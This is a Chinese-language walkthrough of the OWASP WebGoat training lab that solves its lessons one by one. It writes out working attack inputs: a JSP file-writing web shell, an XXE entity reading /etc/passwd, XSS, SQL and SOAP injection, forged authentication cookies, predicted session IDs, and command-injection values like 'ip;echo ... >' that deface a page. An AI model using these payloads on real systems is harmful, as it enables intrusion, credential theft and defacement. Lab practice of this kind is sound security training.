## Insecure Storage

### Encoding Basics

本课将使用户熟悉不同的编码方案。

输入字符串“abc”。 在下面的列表中，您可以看到字符串的编码值。 对于 rot13 编码，这是“nop”。 现在输入一个字符串“a c”并查看 url 编码。

照做即可

## Malicious Execution

恶意执行

### Malicious File Execution

下面的表格允许您上传将显示在此页面上的图像。 像这样的功能通常在基于 Web 的讨论板和社交网站上找到。 此功能易受恶意文件 nt 执行的影响。

为了通过本课，上传并运行恶意文件。 为了证明你的文件可以执行，它应该创建另一个名为：

/home/macr0phag3/Downloads/.extract/webapps/WebGoat/mfe_target/guest.txt

一旦你创建了这个文件，你将通过这个课程。

先传一个正常图片，看看路径。然后再传一个 jsp（shell.jsp）

```gradle
<HTML>

<% java.io.File file= new java.io.File("/home/macr0phag3/Downloads/.extract/webapps/WebGoat/mfe_target/guest.txt");file.createNewFile();%>

</HTML>
```

访问 shell.jsp 就通过了

## Parameter Tampering

### Bypass HTML Field Restrictions

绕过 HTML 字段限制

下面的表单使用 HTML 表单字段限制。 为了通过本课，请提交包含不允许值的每个字段的表单。 您必须在一个表单提交中为所有六个字段提交无效值。

先用 F12 把 disables 改了，然后在抓包，把每个参数都随便改改，提交即可

### XML External Entity (XXE)

*您正在寻找来自马萨诸塞州波士顿的机票代码 BOS，以获得理想的假期。 尝试搜索一张票。*尝试在搜索表单中找到缺陷并列出操作系统的根目录。

抓包，将 xml 改为

```xml
<?xml version="1.0"?>
	 <!DOCTYPE foo [
	 <!ENTITY myentity SYSTEM "file:///etc/passwd-" >]>
	<searchForm>
		<from>&myentity;</from>
	</searchForm>
```

### Exploit Hidden Fields

尝试购买低于购买价格的 HDTV，如果您还没有购买。

抓包改 Price 即可

### Exploit Unchecked Email

此表单是客户支持页面的示例。 使用下面的表单尝试：
1）发送恶意脚本到网站管理员。
2）从 OWASP 向恶意脚本发送一个恶意脚本。

先插入 `<script>alert('xss')</script>` 发送，然后在抓包随便改改 email

### Bypass Client Side JavaScript Validation

本网站执行客户端和服务器端验证。 对于这个练习，你的工作是打破客户端验证并发送它不期望的网站输入。 你必须同时打破所有 7 个验证器。

抓包，把每个参数都改为不符合正则的就行，比如每个参数都加一个 `!`

## Session Management Flaws

### Spoof an Authentication Cookie

用户应该能够绕过认证检查。 使用 webgoat / webgoat 帐户登录以查看会发生什么情况。 你也可以尝试 aspect/aspect。 当您了解身份验证 cookie 时，请尝试将您的身份更改为 alice。

`65432ubphcfx webgoat`

`65432ubphcfx webgoat`

`65432udfqtb aspect`

`65432udfqtb aspect`

数字部分貌似没变，字母部分看上去像凯撒，爆破了一下：

```mipsasm
vcqidgy
wdrjehz
xeskfia
yftlgjb
zgumhkc
ahvnild
biwojme
cjxpknf
dkyqlog
elzrmph
fmasnqi
gnbtorj
hocupsk
ipdvqtl
jqewrum
krfxsvn
lsgytwo
mthzuxp
nuiavyq
ovjbwzr
pwkcxas
qxldybt
rymezcu
sznfadv
taogbew
```

找来找去没看到 web，后来发现最后一行。。。

那么如法炮制 `alice` 即可，为 `fdjmb`

### Hijack a Session

开发自己会话 ID 的应用程序开发人员经常忘记包含安全性所需的复杂性和随机性。 如果用户特定的会话 ID 不是复杂且随机的，那么应用程序很容易受到基于会话的暴力攻击。

尝试访问属于他人的已认证会话。

测试了一下，看上去每次访问 Cookie 的 `-` 之前的哦数字都是+1 递增的。如果客户端发送给 Web 服务器的请求里面没有会话标识的话，服务器会从新生成一个新的会话标识并通过 Cookie 返回给客户端。既然存在他人的认证会话，那么必定有一个 Cookie 是被占用的，也就是分配给我们的 Cookie 存在跳跃。

利用 bs 的 Intruder 测试一下，把 payload 放在 password 即可，payload 改为数字型，先发 50 个看看。结果发现在 25，26 个请求中出现断层：

25：

```
HTTP/1.1 200 OK
Server: Apache-Coyote/1.1
Set-Cookie: WEAKID=12875-1523008242367
Content-Type: text/html;charset=ISO-8859-1
Content-Length: 1281
Date: Fri, 06 Apr 2018 09:50:42 GMT
Connection: close
```

26

```apache
HTTP/1.1 200 OK
Server: Apache-Coyote/1.1
Set-Cookie: WEAKID=12877-1523008242369
Content-Type: text/html;charset=ISO-8859-1
Content-Length: 1307
Date: Fri, 06 Apr 2018 09:50:42 GMT
Connection: close
```

那么也就意味着，12876 给了某个合法用户

而 `-` 后面很像毫秒级的时间戳，看看是不是：

1523008242367：2018/4/6 17:50:42

1523008242369：2018/4/6 17:50:42

看来后面的应该是 1523008242368 了

搞定

### Session Fixation

#### Strage 1

第 1 阶段：你是黑客乔，你想从简偷走这个会话。 发送准备好的电子邮件给受害者，看起来像银行的官方电子邮件。 模板消息在下面准备好，您需要在电子邮件内的链接中添加会话 ID（SID）。 改变链接以包含 SID。

在 href 后面加上 `&SID=666666 即可`

#### Strage 2

第 2 阶段：现在你是受害者 Jane，他收到下面的电子邮件。 如果您用鼠标指向链接，您会看到包含 SID。 点击它看看会发生什么。

#### Stage 3

登陆 Jane 的帐号

#### Stage 4

点击链接，然后把 url 改为的 sid 改为之前在邮件里设置的 sid

## Web Services

### Create a SOAP Request

#### Stage 1

Web 服务通过使用 SOAP 请求进行通信。 这些请求被提交给 Web 服务以尝试执行 Web 服务定义语言（WSDL）中定义的功能。 让我们学习一些关于 WSDL 文件的知识。 查看 WebGoat 的 Web 服务描述语言（WSDL）文件。
总目标：

尝试使用浏览器或 Web 服务工具连接到 WSDL。 Web 服务的 URL 为：http：// localhost / WebGoat / services / SoapRequest 通常可以通过在 Web 服务请求的末尾添加一个？ WSDL 来查看 WSDL。 您必须访问 2 个操作才能通过本课程。

先看一个简易版的标签描述:

```xml
<definitions>
   <types>
      定义 web service 使用的数据类型。为了最大程度的平台中立性，WSDL 使用 XML Schema
      语法来定义自己数据类型，而不是采用任何既有的编程语言的数据类型。
   </types>
   <message>
     定义一个操作的数据元素。术语 Message 让人有点摸不着头脑，
     其实就是在定义参数（参数的名字及类型，类型由前面的 types 节定义）。
   </message>
   <portType>
      WSDL 中最重要的元素。也是一个让人摸不着头脑的术语。其实就是定义接口的名称。
      接口中的函数使用<operation>元素来声明，函数的名字为 operation 元素的 name 属性，
      输入参数使用 input message 声明，输出参数使用 output message 声明
  </operation>
   </portType>
   <binding>
      该部分指定接口与底层实现协议的实现细节。 该节跟编程没有直接的对应关系。
   </binding>
   <service>
      该部分用于指定实现了该接口的一个实例
   </service>
</definitions>
```

一共 4 个 operation

#### Stage 2

int

#### Stage 3

抓包，修改一下参数：

1. `POST http://localhost/WebGoat/services/SoapRequest HTTP/1.1`
2. `Content-Type: text/xml`
3. `SOAPAction:`
4. 第一次发

   ```xml
   <?xml version="1.0" encoding="UTF-8"?>

   <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"

   xmlns:xsd="http://www.w3.org/2001/XMLSchema"

   xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">

   <SOAP-ENV:Body>

   <ns1:getFirstName SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/" xmlns:ns1="http://lessons">

   <id xsi:type="xsd:int">101</id>

    </ns1:getFirstName>

   </SOAP-ENV:Body>

   </SOAP-ENV:Envelope>
   ```

   ​
5. 第二次发：

```xml
SOAPAction:

<?xml version="1.0" encoding="UTF-8"?>

<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"

xmlns:xsd="http://www.w3.org/2001/XMLSchema"

xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">

<SOAP-ENV:Body>

<ns1:getLastName SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/" xmlns:ns1="http://lessons">

<id xsi:type="xsd:int">101</id>

 </ns1:getLastName>

</SOAP-ENV:Body>

</SOAP-ENV:Envelope>
```

Joe Snow~

### WSDL Scanning

Web 服务通过使用 SOAP 请求进行通信。 这些请求被提交给 Web 服务以尝试执行 Web 服务定义语言（WSDL）文件中定义的功能。

总目标：

该屏幕是 Web 服务的 API。 检查此 Web 服务的 WSDL 文件并尝试获取一些客户信用编号。

要拿到 CreditCardID，看 API，函数为 getCreditCard，抓包改一下参数即可。修改的参数和上一题一样，注意，POST 的 url。发包过去就好了

### Web Service SQL Injection

总目标：

检查 Web 服务描述语言（WSDL）文件并尝试获取多个客户信用卡号码。 您不会看到返回到此屏幕的结果。 当你相信你已经成功时，刷新页面并寻找'绿色星星'

和上一题一样，payload 为：

`1 OR 1=1`

这 2 题推荐一下 bursuite 下的插件 wsdler，超级好用（手动构造 xml 简直不要太爽

### Web Service SAX Injection

注入这个即可：

```bash
666</password>      <id xsi:type='xsd:int'>102</id>       <password xsi:type='xsd:string'>777
```

## Admin Functions

课程完成的纵览

## The CHALLENGE

您的任务是打破身份验证方案，从数据库中窃取所有信用卡，然后污损网站。 你将不得不使用你在其他课程中学到的许多技巧。 这个网站的主要网页是'webgoat_challenge_guest.jsp'

#### Stage 1

随便填了用户名密码，抓包，对所有的参数尝试进行注入，代码缺陷攻击，均无效。然后对那个隐藏的 usr 起了疑心，搜了一下，发现是智者为王，一个源自英国的电视游戏节目。作者肯定不会无缘无故选这个，按照 CTF 的尿性，和这个节目有关的东西十有八九是线索，然后找到了主持人常说的一句话：You are the weakest link, goodbye

随便填了用户名密码，抓包，对所有的参数尝试进行注入，代码缺陷攻击，均无效。然后对那个隐藏的 usr 起了疑心，搜了一下，发现是 `智者为王`，一个源自英国的电视游戏节目。作者肯定不会无缘无故选这个，按照 CTF 的尿性，和这个节目有关的东西十有八九是线索，然后找到了主持人常说的一句话：`You are the weakest link, goodbye`

加上 usr 的 `youaretheweakestlink`，猜测这是一对用户名/密码，登陆，成功了。。。

#### Stage 2

在 Cookie 中的 usr 存在 SQL 注入，注意 base64 编码

#### Stage 3

抓包，改 File 即可：

不知道路径，慢慢来

1. `ip;pwd` => `/home/macr0phag3/Downloads`
2. ```
   ip;find -name "webgoat_challenge_guest.jsp"=>./.extract/webapps/WebGoat/webgoat_challenge_guest.jsp

   ````bash
   3. ```1
      ip;echo 'Hack by Tr0y' > /home/XXXXXX/Downloads/.extract/webapps/WebGoat/webgoat_challenge_guest.jsp
   ````

## 完结

**这个靶场很有意思，做完提升了不少~~**

来呀快活呀

![](./images/01.webp)
